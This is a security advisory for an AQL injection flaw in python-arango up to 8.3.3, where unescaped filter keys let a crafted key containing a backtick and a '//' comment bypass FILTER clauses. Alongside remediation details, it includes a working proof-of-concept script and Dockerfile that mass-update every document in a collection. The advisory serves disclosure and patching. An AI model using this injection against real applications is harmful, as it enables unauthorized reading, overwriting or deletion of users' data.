---
id: "ghsa-p3g4-mcgr-866r"
title: "GHSA-p3g4-mcgr-866r: python-arango: AQL Injection via Unsanitized Filter Field Names in `build_filter_conditions()`"
aliases:
  - "GHSA-p3g4-mcgr-866r"
  - "CVE-2026-161190"
order: 79738770
ghsa:
  id: "GHSA-p3g4-mcgr-866r"
  severity: "HIGH"
  published: "2026-12-29T23:53:56Z"
  modified: "2026-12-29T23:53:57Z"
  ecosystems:
    - "PyPI"
  packages:
    - "python-arango"
  cwes:
    - "CWE-943"
---

# GHSA-p3g4-mcgr-866r: python-arango: AQL Injection via Unsanitized Filter Field Names in \`build_filter_conditions()\`

| Field | Value |
| --- | --- |
| Advisory | GHSA-p3g4-mcgr-866r |
| Aliases | CVE-2026-161190 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-943](https://cwe.mitre.org/data/definitions/943.html) |
| Published | 2026-12-29T23:53:56Z |
| Modified | 2026-12-29T23:53:57Z |
| Reviewed by GitHub | 2026-12-29T23:53:56Z |
| Published by NVD | 2026-12-28T19:18:42Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | python-arango | introduced 7.6.1, fixed 8.3.4 | \<= 8.3.3 |

## Details

##### Vendor advisory

**Fixed in python-arango 8.3.4.**

Affected: python-arango 7.6.1 through 8.3.3. In 7.6.0 and earlier, `Collection.find` sends the filters to `PUT /_api/simple/by-example` and no AQL is built from the keys, so those versions are not affected. python-arango-async has the same defect up to 1.2.3, fixed in 1.2.4, covered by GHSA-x376-cmxx-85c7.

Verification: at 8.3.3, `build_filter_conditions` in `arango/utils.py` writes each filter key into the query text (`doc.{field} == ...`, backtick-quoted only when the key has no dot). At 8.3.4 the key is passed as a bind parameter (`doc[@filter_field_N]`, and for dotted keys each part as its own bind parameter), so no caller-supplied key reaches the query text. `find`, `update_match`, `replace_match` and `delete_match` all build their filters through it. Dotted keys still resolve nested attributes.

##### Remediation

Upgrade to python-arango 8.3.4 or later. Until then, do not pass untrusted input as filter field names.

#### AQL Injection via Unsanitized Filter Field Names in `build_filter_conditions()`

##### Summary

`python-arango` 8.3.3 builds AQL (ArangoDB Query Language) filter clauses by interpolating caller-supplied dictionary **keys** directly into a query string with only backtick-quoting. Because AQL's backtick-delimited identifier syntax can be broken out of with a literal backtick in the key, and the `//` single-line comment discards the trailing debris, an attacker who controls any filter key can bypass or nullify `FILTER` conditions entirely. The result is unauthorized full-collection read (`find`), mass update (`update_match`), mass replace (`replace_match`), and mass delete (`delete_match`) — all without knowledge of valid field values. CVSS base score is **8.8 (High)**.

##### Details

`build_filter_conditions()` in `arango/utils.py` iterates over a caller-supplied `filters` dict and constructs an AQL `FILTER` clause through string concatenation:

```python
# arango/utils.py:124-126
for k, v in filters.items():
    field = k if "." in k else f"`{k}`"
    conditions.append(f"doc.{field} == {json.dumps(v)}")
```

**Root cause:** The key `k` is wrapped in backticks only when it contains no `.`. Backtick characters already present in the key are not escaped, and AQL special syntax — including the single-line comment marker `//` and the block comment markers `/* … */` — is never stripped or validated. This is a classic identifier-context injection: the developer assumed backtick-quoting would neutralize the key, but any key containing a backtick breaks out of the identifier context immediately.

**Affected public API methods** (all call `build_filter_conditions` and forward the resulting AQL to `/_api/cursor`):

| Method | Effect if exploited |
| --- | --- |
| `Collection.find(filters)` | Full-collection data disclosure |
| `Collection.update_match(filters, body)` | Mass document update |
| `Collection.replace_match(filters, body)` | Mass document replace |
| `Collection.delete_match(filters)` | Mass document delete |

**Data-flow trace:**

1. `arango/collection.py:786` — public `find()` entry point; `filters` accepted from caller.
2. `arango/collection.py:811` — only a `dict` type assertion; no key validation.
3. `arango/collection.py:821` — `build_filter_conditions(filters)` called; result interpolated into AQL template.
4. `arango/utils.py:125` — `field = k if "." in k else f"\`{k}\`"` — no escaping of embedded backticks.
5. `arango/utils.py:126` — `conditions.append(f"doc.{field} == {json.dumps(v)}")` — raw string concatenation.
6. `arango/collection.py:830-831` — assembled AQL sent to `/_api/cursor` via `arango/connection.py:166-169` → `arango/http.py:230-234`.

Identical code paths exist for `update_match` (collection.py:1925), `replace_match` (collection.py:2094), and `delete_match` (collection.py:2253).

**Injection mechanism:**

Given the crafted key `role\` == 'nope' OR true //`, the builder produces:

```
FILTER doc.`role` == 'nope' OR true //` == "x"
```

ArangoDB parses this as:

```
FILTER doc.`role` == 'nope' OR true   ← always evaluates to TRUE
// ` == "x"                           ← remainder discarded by line comment
```

Every document in the collection satisfies the filter, so `update_match`, `replace_match`, and `delete_match` affect all documents, and `find` returns all documents.

##### PoC

**Requirements:** Docker, Python 3, `python-arango` 8.3.3 installed from the vulnerable source tree.

**Step 1 — Start ArangoDB:**

```bash
docker run -d --rm --name pyarango-poc \
  -e ARANGO_ROOT_PASSWORD=testpass \
  -p 18529:8529 arangodb:3.12
# Wait ~10 s for ArangoDB to become ready
```

**Step 2 — Run the exploit script:**

```python
# poc.py
from arango import ArangoClient
from arango.utils import build_filter_conditions

client = ArangoClient(hosts="http://127.0.0.1:18529")
db = client.db("_system", username="root", password="testpass")

col_name = "vuln001_poc"
if db.has_collection(col_name):
    db.delete_collection(col_name)
col = db.create_collection(col_name)
col.insert_many([
    {"_key": "doc_a", "role": "user",  "compromised": False},
    {"_key": "doc_b", "role": "admin", "compromised": False},
])

# --- Baseline: legitimate filter, should match 0 docs ---
benign_filter = {"role": "nope"}
baseline_count = col.update_match(benign_filter, {"compromised": True})
print(f"Benign filter updated: {baseline_count} docs")   # expected: 0

# Reset
col.update_match({}, {"compromised": False})

# --- Exploit: injected filter key bypasses FILTER clause ---
injected_key    = "role` == 'nope' OR true //"
injected_filter = {injected_key: "x"}
print("Generated AQL:", build_filter_conditions(injected_filter))
exploit_count   = col.update_match(injected_filter, {"compromised": True})
print(f"Injected filter updated: {exploit_count} docs")  # expected: 2 (all)
print(sorted((d["_key"], d["role"], d["compromised"]) for d in col.all()))
```

**Expected output:**

```
Benign filter updated: 0 docs
Generated AQL: FILTER doc.`role` == 'nope' OR true //` == "x"
Injected filter updated: 2 docs
[('doc_a', 'user', True), ('doc_b', 'admin', True)]
```

**Dynamic reproduction result (Phase 2):**

The PoC was executed inside a Docker image built from the vulnerable source tree against a live ArangoDB 3.12 container. Output confirmed:

```
[PASS] EXPLOIT CONFIRMED
       Benign filter updated : 0 / 2 documents
       Injected filter updated: 2 / 2 documents
       All documents compromised: True

[EVIDENCE]
  Generated AQL (injected): FILTER doc.`role` == 'nope' OR true //` == "x"
  Updated docs            : [('doc_a', 'user', True), ('doc_b', 'admin', True)]
```

**Dockerfile used for reproduction:**

```dockerfile
FROM arangodb:3.12
RUN apk add --no-cache python3 py3-pip curl bash
COPY repo/ /app/python-arango/
COPY vuln-001/poc.py /app/poc.py
COPY vuln-001/docker-entrypoint-poc.sh /app/docker-entrypoint-poc.sh
RUN SETUPTOOLS_SCM_PRETEND_VERSION=8.3.3 \
    pip3 install --break-system-packages /app/python-arango/
ENV ARANGO_ROOT_PASSWORD=testpass
RUN chmod +x /app/docker-entrypoint-poc.sh
ENTRYPOINT ["/app/docker-entrypoint-poc.sh"]
```

##### Impact

This is an **AQL (query-language) injection** vulnerability analogous to SQL injection.

**Who is impacted:**

Any application that:
1. Uses `python-arango` ≤ 8.3.3, and
2. Passes attacker-influenced data as dictionary **keys** to `find()`, `update_match()`, `replace_match()`, or `delete_match()`.

This pattern is common in REST APIs that forward filter parameters from request bodies or query strings directly into the SDK helpers.

**Consequences:**

- **Confidentiality (High):** An attacker can bypass `FILTER` in `find()` to exfiltrate all documents in a collection, regardless of intended access controls.
- **Integrity (High):** An attacker can use `update_match()` or `replace_match()` with an always-true filter to overwrite every document in a collection.
- **Availability (High):** An attacker can use `delete_match()` with an always-true filter to delete every document in a collection.

No special privileges within the application are required beyond the ability to supply filter keys (e.g., via a JSON body in a REST request). Database-level credentials are held by the consuming service, not the attacker.

##### Reproduction artifacts

###### `Dockerfile`

```dockerfile
FROM arangodb:3.12

# Install Python3, bash, and curl for health-checking (Alpine-based image)
RUN apk add --no-cache python3 py3-pip curl bash

# Copy the python-arango source (vulnerable version 8.3.3) and PoC
COPY repo/ /app/python-arango/
COPY vuln-001/poc.py /app/poc.py
COPY vuln-001/docker-entrypoint-poc.sh /app/docker-entrypoint-poc.sh

# Install the vulnerable library from the local source tree.
# SETUPTOOLS_SCM_PRETEND_VERSION is required because the repo was cloned
# without its full git history, so setuptools-scm cannot auto-detect the version.
RUN SETUPTOOLS_SCM_PRETEND_VERSION=8.3.3 \
    pip3 install --break-system-packages /app/python-arango/

# ArangoDB root password used by both server init and poc.py
ENV ARANGO_ROOT_PASSWORD=testpass

RUN chmod +x /app/docker-entrypoint-poc.sh

# Override the default arangodb entrypoint so we can run the PoC after startup
ENTRYPOINT ["/app/docker-entrypoint-poc.sh"]
```

###### `poc.py`

```python
"""
VULN-001 PoC — AQL Injection via Unsanitized Filter Field Names in build_filter_conditions()

Library : python-arango 8.3.3 (ArangoDB-Community/python-arango commit 852db70)
File    : arango/utils.py:124-128

The vulnerable code builds AQL filter conditions by interpolating dict keys directly
into the query string, wrapping them only in backticks.  An attacker can close the
backtick early, inject arbitrary AQL (e.g. "OR true"), and use the AQL single-line
comment marker "//" to discard the trailing cruft.

Vulnerable code path:
    arango/utils.py:125  field = k if "." in k else f"`{k}`"
    arango/utils.py:126  conditions.append(f"doc.{field} == {json.dumps(v)}")
    arango/collection.py:821  → /_api/cursor

Expected result (exploit succeeds):
    [STEP 1] Normal filter updates 0 documents  (role == 'nope' matches nothing)
    [STEP 2] Injected filter updates ALL 2 documents  (OR true bypasses the filter)
    EXIT 0
"""

import sys
import json

try:
    from arango import ArangoClient
    from arango.utils import build_filter_conditions
except ImportError as exc:
    print(f"[ERROR] Failed to import python-arango: {exc}", file=sys.stderr)
    sys.exit(1)

ARANGO_URL = "http://127.0.0.1:8529"
ARANGO_USER = "root"
ARANGO_PASS = "testpass"
COLLECTION_NAME = "vuln001_poc"

SEPARATOR = "=" * 70


def banner(msg: str) -> None:
    print(f"\n{SEPARATOR}")
    print(f"  {msg}")
    print(SEPARATOR)


def main() -> int:
    banner("VULN-001 — AQL Injection PoC  (python-arango 8.3.3)")

    # --- Connect -------------------------------------------------------
    print(f"[*] Connecting to ArangoDB at {ARANGO_URL}")
    client = ArangoClient(hosts=ARANGO_URL)
    db = client.db("_system", username=ARANGO_USER, password=ARANGO_PASS)
    print("[*] Connected successfully.")

    # --- Setup: fresh collection with two known documents --------------
    print(f"[*] Setting up collection '{COLLECTION_NAME}'")
    if db.has_collection(COLLECTION_NAME):
        db.delete_collection(COLLECTION_NAME)
    col = db.create_collection(COLLECTION_NAME)

    seed_docs = [
        {"_key": "doc_a", "role": "user",  "compromised": False},
        {"_key": "doc_b", "role": "admin", "compromised": False},
    ]
    col.insert_many(seed_docs)
    print(f"[*] Inserted {len(seed_docs)} documents: {[d['_key'] for d in seed_docs]}")

    # ===================================================================
    # STEP 1 — Baseline: legitimate filter that should match 0 documents
    # ===================================================================
    banner("STEP 1 — Baseline (legitimate filter, no injection)")

    benign_filter = {"role": "nope"}
    benign_aql = build_filter_conditions(benign_filter)
    print(f"[*] Filter dict  : {json.dumps(benign_filter)}")
    print(f"[*] Generated AQL: {benign_aql}")

    baseline_count = col.update_match(benign_filter, {"compromised": True})
    print(f"[*] Documents updated by benign filter: {baseline_count}")

    docs_after_baseline = sorted(
        (d["_key"], d["compromised"]) for d in col.all()
    )
    print(f"[*] Documents after baseline update   : {docs_after_baseline}")

    if baseline_count != 0:
        print("[FAIL] Baseline update should have matched 0 documents.", file=sys.stderr)
        return 1
    if any(compromised for _, compromised in docs_after_baseline):
        print("[FAIL] Unexpected: some docs are already compromised.", file=sys.stderr)
        return 1
    print("[OK] Baseline confirmed: 0 documents updated.")

    # ===================================================================
    # STEP 2 — Exploit: injected filter key bypasses the WHERE clause
    #
    # Payload key : role` == 'nope' OR true //
    #
    # build_filter_conditions() produces:
    #   FILTER doc.`role` == 'nope' OR true //` == "x"
    #                                ^^^^^^^^  ← always True
    #                                          ^^^ AQL line comment starts here
    #
    # ArangoDB evaluates this as:
    #   FILTER doc.`role` == 'nope' OR true
    # which is True for every document → all documents are returned/updated.
    # ===================================================================
    banner("STEP 2 — Exploit (AQL injection via crafted filter key)")

    # Reset: make sure both docs have compromised=False
    col.update_match({}, {"compromised": False})

    injected_key = "role` == 'nope' OR true //"
    injected_filter = {injected_key: "x"}
    injected_aql = build_filter_conditions(injected_filter)

    print(f"[*] Injected key : {repr(injected_key)}")
    print(f"[*] Filter dict  : {json.dumps(injected_filter)}")
    print(f"[*] Generated AQL: {injected_aql}")
    print()
    print("    ← AQL interpretation:")
    print("      doc.`role` == 'nope'   → False for both docs")
    print("      OR true                → overrides, entire FILTER = True")
    print("      //` == \"x\"            → commented out by AQL single-line comment")

    exploit_count = col.update_match(injected_filter, {"compromised": True})
    print(f"\n[*] Documents updated by injected filter: {exploit_count}")

    docs_after_exploit = sorted(
        (d["_key"], d["role"], d["compromised"]) for d in col.all()
    )
    print(f"[*] Documents after exploit update      : {docs_after_exploit}")

    # --- Verdict -------------------------------------------------------
    banner("VERDICT")

    all_compromised = all(compromised for _, _, compromised in docs_after_exploit)
    expected_count  = len(seed_docs)

    if exploit_count == expected_count and all_compromised:
        print("[PASS] EXPLOIT CONFIRMED")
        print(f"       Benign filter updated : {baseline_count} / {expected_count} documents")
        print(f"       Injected filter updated: {exploit_count} / {expected_count} documents")
        print(f"       All documents compromised: {all_compromised}")
        print()
        print("[EVIDENCE]")
        print(f"  Generated AQL (injected): {injected_aql}")
        print(f"  Updated docs            : {docs_after_exploit}")
        return 0
    else:
        print("[FAIL] Exploit did NOT produce the expected result.", file=sys.stderr)
        print(f"       exploit_count={exploit_count}, expected={expected_count}", file=sys.stderr)
        print(f"       all_compromised={all_compromised}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
```

## References

- WEB: <https://github.com/arangodb/python-arango/security/advisories/GHSA-p3g4-mcgr-866r>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-161190>
- WEB: <https://github.com/arangodb/python-arango/pull/407>
- WEB: <https://github.com/arangodb/python-arango/commit/65f5dc66d5ed3c6ca3f906f52a4879901e6fcf6c>
- PACKAGE: <https://github.com/arangodb/python-arango>
- WEB: <https://github.com/arangodb/python-arango/releases/tag/8.3.4>
